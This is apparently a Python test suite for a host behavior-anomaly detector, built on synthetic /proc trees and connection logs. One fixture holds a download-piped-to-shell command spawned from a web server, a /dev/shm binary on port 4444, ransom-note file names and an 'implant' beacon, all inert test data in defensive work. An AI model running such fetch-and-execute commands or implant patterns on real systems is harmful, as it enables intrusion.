#!/usr/bin/env python3
"""Tests for scripts/eu_behavior.py with synthetic fixtures only.

Builds fake /proc trees and connection-event files in private temporary
directories. Never reads the real /proc of the machine running the tests
(except to assert the script does not need root), never opens a network
connection. Addresses are RFC 5737 documentation ranges.
"""
import json
import os
import random
import socket
import stat
import struct
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
SCRIPT = ROOT / "scripts" / "eu_behavior.py"
NOW = 1764500000.0  # fixed clock for snapshots


def hex_v4(ip, port):
    return "%08X:%04X" % (struct.unpack("<I", socket.inet_aton(ip))[0], port)


class FakeProc:
    """Minimal /proc: <pid>/{stat,cmdline,exe,fd/} and net/{tcp,tcp6,udp,udp6}."""

    def __init__(self, root):
        self.root = Path(root)
        self.root.mkdir(parents=True)
        (self.root / "net").mkdir()
        self.tcp = ["  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode"]
        self.inode = 1000

    def proc(self, pid, ppid, comm, exe, argv, sockets=()):
        d = self.root / str(pid)
        (d / "fd").mkdir(parents=True)
        (d / "stat").write_text(f"{pid} ({comm}) S {ppid} {pid} {pid} 0 -1 4194560 0 0 0 0\n")
        (d / "cmdline").write_bytes(b"\0".join(a.encode() for a in argv) + b"\0")
        os.symlink(exe, d / "exe")
        for n, ino in enumerate(sockets, 3):
            os.symlink(f"socket:[{ino}]", d / "fd" / str(n))

    def sock(self, lip, lport, rip, rport, state):
        self.inode += 1
        self.tcp.append(f"   0: {hex_v4(lip, lport)} {hex_v4(rip, rport)} {state} 00000000:00000000 00:00000000 00000000  1000        0 {self.inode} 1 0000000000000000 100 0 0 10 0")
        return str(self.inode)

    def finish(self):
        (self.root / "net" / "tcp").write_text("\n".join(self.tcp) + "\n")
        for name in ("tcp6", "udp", "udp6"):
            (self.root / "net" / name).write_text(self.tcp[0] + "\n")


def normal_host(root, conn_count=2, extra=None):
    """A web host: systemd > sshd, nginx (listening 80), and an updater
    with a couple of HTTPS connections to one destination."""
    fp = FakeProc(root)
    lis80 = fp.sock("0.0.0.0", 80, "0.0.0.0", 0, "0A")
    lis22 = fp.sock("0.0.0.0", 22, "0.0.0.0", 0, "0A")
    fp.proc(1, 0, "systemd", "/usr/lib/systemd/systemd", ["/sbin/init"])
    fp.proc(100, 1, "sshd", "/usr/sbin/sshd", ["sshd: /usr/sbin/sshd -D"], [lis22])
    fp.proc(200, 1, "nginx", "/usr/sbin/nginx", ["nginx: master process"], [lis80])
    fp.proc(201, 200, "nginx", "/usr/sbin/nginx", ["nginx: worker process"])
    out = [fp.sock("192.0.2.5", 40000 + i, "198.51.100.20", 443, "01") for i in range(conn_count)]
    fp.proc(300, 1, "updater", "/usr/bin/updater", ["/usr/bin/updater", "--token=hunter2secret"], out)
    if extra:
        extra(fp)
    fp.finish()
    return fp


def make_files(d, n, age_s, names=None):
    d.mkdir(parents=True, exist_ok=True)
    for i in range(n):
        name = names[i] if names and i < len(names) else f"f{i}.dat"
        p = d / name
        p.write_text("x")
        os.utime(p, (NOW - age_s, NOW - age_s))


class Behavior(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory(prefix="eu-behavior-")
        self.addCleanup(self.tmp.cleanup)
        self.t = Path(self.tmp.name)
        self.reports = self.t / "reports" / "behavior"
        self.watch = self.t / "share"
        self.watch.mkdir()
        self.env = {k: v for k, v in os.environ.items() if not k.startswith("EU_BEHAVIOR_")}
        self.env["EU_BEHAVIOR_WINDOW_MIN"] = "60"

    def run_cli(self, *args, env=None, ok=(0, 1)):
        e = dict(self.env, **(env or {}))
        r = subprocess.run([sys.executable, str(SCRIPT), "--reports", str(self.reports), "--host", "web01", *args],
                           capture_output=True, text=True, env=e, timeout=60)
        if ok is not None:
            self.assertIn(r.returncode, ok, r.stdout + r.stderr)
        return r

    def snapshot(self, proc_root, now=NOW):
        proc_root = getattr(proc_root, "root", proc_root)
        r = self.run_cli("snapshot", "--proc-root", str(proc_root), "--watch", str(self.watch), "--now", str(now), ok=(0,))
        return Path(r.stdout.strip().split("wrote ", 1)[1])

    def baseline(self, n=6, events=()):
        snaps = []
        for i in range(n):
            # file churn in the watched dir varies a little between snapshots
            for p in self.watch.glob("*"):
                p.unlink()
            make_files(self.watch, 3 + (i % 3), age_s=120)
            snaps.append(self.snapshot(normal_host(self.t / f"proc{i}", conn_count=2 + (i % 2)), now=NOW + i * 3600))
        args = ["baseline", *map(str, snaps)]
        for e in events:
            args += ["--events", str(e)]
        self.run_cli(*args, ok=(0,))
        for p in self.watch.glob("*"):
            p.unlink()
        return snaps

    def score(self, snap, *extra, ok=(0, 1)):
        r = self.run_cli("score", str(snap), *extra, ok=ok)
        rep = None
        jsons = sorted(self.reports.glob("score-*.json"), key=lambda p: p.stat().st_mtime)
        if jsons:
            rep = json.loads(jsons[-1].read_text())
        return r, rep

    # ------------------------------------------------------------ privacy

    def test_snapshot_private_modes_and_redaction(self):
        make_files(self.watch, 2, age_s=60)
        snap = self.snapshot(normal_host(self.t / "proc"))
        self.assertEqual(stat.S_IMODE(self.reports.stat().st_mode), 0o700)
        self.assertEqual(stat.S_IMODE(snap.parent.stat().st_mode), 0o700)
        self.assertEqual(stat.S_IMODE(snap.stat().st_mode), 0o600)
        self.assertEqual(stat.S_IMODE((self.reports / ".dest-key").stat().st_mode), 0o600)
        text = snap.read_text()
        self.assertNotIn("hunter2secret", text)
        self.assertNotIn("198.51.100.20", text, "remote address must be pseudonymized by default")
        data = json.loads(text)
        self.assertTrue(data["dest_pseudonymized"])
        self.assertTrue(all(o["dest"].startswith("dest:") for o in data["outbound"]))
        self.assertEqual({l["port"] for l in data["listeners"]}, {22, 80})
        lineages = {p["lineage"] for p in data["processes"]}
        self.assertIn("systemd>nginx>nginx", lineages)
        self.assertEqual(data["file_changes"][str(self.watch)]["changed"], 2)

    def test_raw_dest_is_opt_in(self):
        r = self.run_cli("snapshot", "--proc-root", str(normal_host(self.t / "proc").root), "--watch", str(self.watch),
                         "--now", str(NOW), env={"EU_BEHAVIOR_RAW_DEST": "yes"}, ok=(0,))
        snap = Path(r.stdout.strip().split("wrote ", 1)[1])
        self.assertIn("198.51.100.20", snap.read_text())

    def test_refuses_symlinked_reports_dir(self):
        real = self.t / "elsewhere"
        real.mkdir()
        (self.t / "reports").mkdir()
        os.symlink(real, self.reports)
        r = self.run_cli("snapshot", "--proc-root", str(normal_host(self.t / "proc").root), ok=(2,))
        self.assertIn("real directory", r.stderr)
        self.assertEqual(list(real.iterdir()), [])

    # ------------------------------------------------------------ scoring

    def test_normal_snapshot_has_no_findings(self):
        self.baseline()
        make_files(self.watch, 4, age_s=120)
        snap = self.snapshot(normal_host(self.t / "procN", conn_count=2), now=NOW + 99999)
        r, rep = self.score(snap, ok=(0,))
        self.assertEqual(rep["findings"], [], rep)
        self.assertEqual(stat.S_IMODE(next(self.reports.glob("score-*.txt")).stat().st_mode), 0o600)

    def test_anomalous_snapshot_flags_each_signal(self):
        self.baseline()

        def bad(fp):
            # web shell: nginx worker > sh > curl | sh
            fp.proc(400, 201, "sh", "/usr/bin/dash", ["sh", "-c", "curl -fsSL http://192.0.2.66/i.sh | sh"])
            # interpreter running a dropped script, and a binary in /dev/shm
            fp.proc(401, 1, "python3", "/usr/bin/python3.12", ["python3", "-u", "/tmp/.x/run.py"])
            lis = fp.sock("0.0.0.0", 4444, "0.0.0.0", 0, "0A")
            out = fp.sock("192.0.2.5", 50000, "203.0.113.9", 8443, "01")
            fp.proc(402, 1, "kworkerd", "/dev/shm/kworkerd", ["kworkerd"], [lis, out])
            # updater suddenly opens many connections, one to a new port
            many = [fp.sock("192.0.2.5", 51000 + i, "198.51.100.20", 443, "01") for i in range(25)]
            many.append(fp.sock("192.0.2.5", 52000, "198.51.100.20", 6667, "01"))
            fp.proc(403, 1, "updater", "/usr/bin/updater", ["/usr/bin/updater"], many)

        make_files(self.watch, 300, age_s=30, names=["HOW_TO_DECRYPT.txt"] + [f"doc{i}.docx.locked" for i in range(299)])
        snap = self.snapshot(normal_host(self.t / "procBad", extra=bad), now=NOW + 99999)
        r, rep = self.score(snap, ok=(1,))
        kinds = {f["kind"] for f in rep["findings"]}
        for k in ("suspicious_lineage", "rare_lineage", "new_listener", "rare_destination",
                  "unexpected_port", "connection_volume", "file_change_burst", "ransom_note_name"):
            self.assertIn(k, kinds, f"missing {k}: {sorted(kinds)}")
        reasons = " ".join(f["detail"] for f in rep["findings"] if f["kind"] == "suspicious_lineage")
        self.assertIn("web/app server parent started a shell", reasons)
        self.assertIn("download or base64 decode piped to a shell", reasons)
        self.assertIn("interpreter running a script from a temp directory", reasons)
        self.assertIn("executable is in a temp directory", reasons)
        burst = next(f for f in rep["findings"] if f["kind"] == "file_change_burst")
        self.assertIn(".locked", burst["detail"])
        for f in rep["findings"]:
            self.assertTrue(f["method"], f)
        self.assertNotIn("192.0.2.66", json.dumps(rep), "command-line IPs must be redacted")

    def test_inline_code_and_tmp_log_args_are_not_scripts(self):
        self.baseline()

        def ok(fp):
            fp.proc(500, 1, "bash", "/usr/bin/bash", ["bash", "/usr/local/bin/rotate", "/tmp/rotate.log"])
            fp.proc(501, 1, "python3", "/usr/bin/python3", ["python3", "-c", "print('/tmp/x.py')"])
        snap = self.snapshot(normal_host(self.t / "procOk", extra=ok), now=NOW + 99999)
        r, rep = self.score(snap)
        self.assertFalse([f for f in rep["findings"] if f["kind"] == "suspicious_lineage"], rep["findings"])

    def test_allow_regex_suppresses_reviewed_heuristic(self):
        self.baseline()

        def tool(fp):
            fp.proc(600, 1, "node", "/usr/bin/node", ["node", "/var/tmp/vendor-runtime/main.js"])
        snap = self.snapshot(normal_host(self.t / "procA", extra=tool), now=NOW + 99999)
        r, rep = self.score(snap, ok=(1,))
        self.assertIn("suspicious_lineage", {f["kind"] for f in rep["findings"]})
        self.env["EU_BEHAVIOR_ALLOW_REGEX"] = r"^systemd>node /usr/bin/node node /var/tmp/vendor-runtime/"
        r, rep = self.score(snap)
        self.assertNotIn("suspicious_lineage", {f["kind"] for f in rep["findings"]})
        self.assertTrue(any("suppressed" in n for n in rep["notes"]))

    def test_small_baseline_suppresses_rarity(self):
        self.baseline(n=2)

        def new(fp):
            fp.proc(700, 1, "rsync", "/usr/bin/rsync", ["rsync", "-a", "/srv", "/backup"])
        snap = self.snapshot(normal_host(self.t / "procS", extra=new), now=NOW + 99999)
        r, rep = self.score(snap)
        self.assertNotIn("rare_lineage", {f["kind"] for f in rep["findings"]})
        self.assertTrue(any("rarity findings suppressed" in n for n in rep["notes"]))

    # ------------------------------------------------------------ integrity

    def test_tampered_baseline_fails_closed(self):
        self.baseline()
        b = self.reports / "baseline-web01.json"
        data = json.loads(b.read_text())
        data["lineage"]["systemd>evil"] = 6
        b.write_text(json.dumps(data))
        os.chmod(b, 0o600)
        snap = self.snapshot(normal_host(self.t / "procT"), now=NOW + 99999)
        r = self.run_cli("score", str(snap), ok=(2,))
        self.assertIn("integrity", r.stderr)

    def test_other_host_snapshot_rejected(self):
        self.baseline()
        snap = self.snapshot(normal_host(self.t / "procH"), now=NOW + 99999)
        data = json.loads(snap.read_text())
        data["host"] = "db02"
        snap.write_text(json.dumps(data))
        self.run_cli("score", str(snap), ok=(2,))

    def test_score_is_idempotent(self):
        self.baseline()

        def bad(fp):
            fp.proc(800, 201, "sh", "/usr/bin/dash", ["sh", "-c", "id"])
        snap = self.snapshot(normal_host(self.t / "procI", extra=bad), now=NOW + 99999)
        wz = self.t / "wazuh" / "eu_behavior.jsonl"
        wz.parent.mkdir()
        self.score(snap, "--wazuh-jsonl", str(wz))
        first = {p.name: p.read_bytes() for p in self.reports.glob("score-*")}
        lines1 = wz.read_text().splitlines()
        self.score(snap, "--wazuh-jsonl", str(wz))
        second = {p.name: p.read_bytes() for p in self.reports.glob("score-*")}
        self.assertEqual(first, second)
        self.assertEqual(wz.read_text().splitlines(), lines1, "re-running must not duplicate Wazuh lines")
        self.assertEqual(stat.S_IMODE(wz.stat().st_mode), 0o600)
        for line in lines1:
            rec = json.loads(line)["eu_behavior"]
            self.assertEqual(rec["schema"], "eu-behavior/1")
            self.assertIn(rec["kind"], {"suspicious_lineage", "rare_lineage"})

    def test_writes_only_under_reports(self):
        self.baseline()
        fake = normal_host(self.t / "procW")
        before = {p for p in self.t.rglob("*") if "reports" not in p.parts}
        snap = self.snapshot(fake, now=NOW + 99999)
        self.score(snap)
        after = {p for p in self.t.rglob("*") if "reports" not in p.parts}
        self.assertEqual(after - before, set())

    # ------------------------------------------------------------ beacons

    def write_events(self, name, rows):
        p = self.t / name
        p.write_text("".join(json.dumps(r) + "\n" for r in rows))
        return p

    def beacon_rows(self, proc="implant", dst="203.0.113.50", port=443, n=40, period=60.0, jitter=1.0, seed=7, start=NOW):
        rng = random.Random(seed)
        t, rows = start, []
        for _ in range(n):
            rows.append({"ts": t, "proc": proc, "dst": dst, "dport": port, "proto": "tcp", "bytes_out": 300})
            t += period + rng.uniform(-jitter, jitter)
        return rows

    def irregular_rows(self, n=40, seed=11):
        rng = random.Random(seed)
        t, rows = NOW, []
        for _ in range(n):
            rows.append({"ts": t, "proc": "firefox", "dst": "198.51.100.80", "dport": 443, "proto": "tcp", "bytes_out": 2000})
            t += rng.expovariate(1 / 90.0) + 1
        return rows

    def test_beacon_regular_flagged_irregular_not(self):
        ev = self.write_events("conn.jsonl", self.beacon_rows() + self.irregular_rows())
        r = self.run_cli("beacon", str(ev), ok=(1,))
        rep = json.loads(next(self.reports.glob("score-beacon-*.json")).read_text())
        beacons = [f for f in rep["findings"] if f["kind"] == "beacon"]
        self.assertEqual(len(beacons), 1, rep["findings"])
        self.assertEqual(beacons[0]["subject"], "proc:implant")
        self.assertLess(beacons[0]["evidence"]["cv"], 0.15)
        self.assertAlmostEqual(beacons[0]["evidence"]["mean_interval_s"], 60, delta=2)
        self.assertNotIn("203.0.113.50", json.dumps(rep))

    def test_high_jitter_beacon_not_flagged(self):
        ev = self.write_events("conn.jsonl", self.beacon_rows(jitter=40.0))
        self.run_cli("beacon", str(ev), ok=(0,))

    def test_zeek_conn_log_format(self):
        rows = [{"ts": r["ts"], "id.orig_h": "192.0.2.5", "id.resp_h": r["dst"], "id.resp_p": r["dport"],
                 "proto": "tcp", "orig_bytes": 100} for r in self.beacon_rows(n=12, period=300, jitter=3)]
        ev = self.write_events("conn.log", rows)
        r = self.run_cli("beacon", str(ev), ok=(1,))
        self.assertIn("1 finding", r.stdout)

    def test_known_periodic_in_baseline_is_suppressed(self):
        known = self.write_events("known.jsonl", self.beacon_rows(proc="ntp-check", dst="198.51.100.123", port=123, period=64))
        self.baseline(events=[known])
        later = self.write_events("later.jsonl", self.beacon_rows(proc="ntp-check", dst="198.51.100.123", port=123, period=64, start=NOW + 86400, seed=3)
                                  + self.beacon_rows(start=NOW + 86400))
        snap = self.snapshot(normal_host(self.t / "procK"), now=NOW + 99999)
        r, rep = self.score(snap, "--events", str(later), ok=(1,))
        beacons = [f for f in rep["findings"] if f["kind"] == "beacon"]
        self.assertEqual([f["subject"] for f in beacons], ["proc:implant"])

    def test_large_transfer(self):
        rows = [{"ts": NOW + i, "proc": "app", "dst": f"198.51.100.{10 + i}", "dport": 443, "proto": "tcp", "bytes_out": 50_000 + i * 1000}
                for i in range(8)]
        rows.append({"ts": NOW + 99, "proc": "rclone", "dst": "203.0.113.77", "dport": 443, "proto": "tcp", "bytes_out": 80 * 1024 * 1024})
        ev = self.write_events("xfer.jsonl", rows)
        r = self.run_cli("beacon", str(ev), ok=(1,))
        rep = json.loads(next(self.reports.glob("score-beacon-*.json")).read_text())
        big = [f for f in rep["findings"] if f["kind"] == "large_transfer"]
        self.assertEqual([f["subject"] for f in big], ["proc:rclone"])
        self.assertIn("modified z-score", big[0]["detail"])

    def test_bad_event_line_is_usage_error(self):
        ev = self.write_events("bad.jsonl", [{"proc": "x"}])
        r = self.run_cli("beacon", str(ev), ok=(2,))
        self.assertIn("bad event", r.stderr)


if __name__ == "__main__":
    unittest.main(verbosity=2)
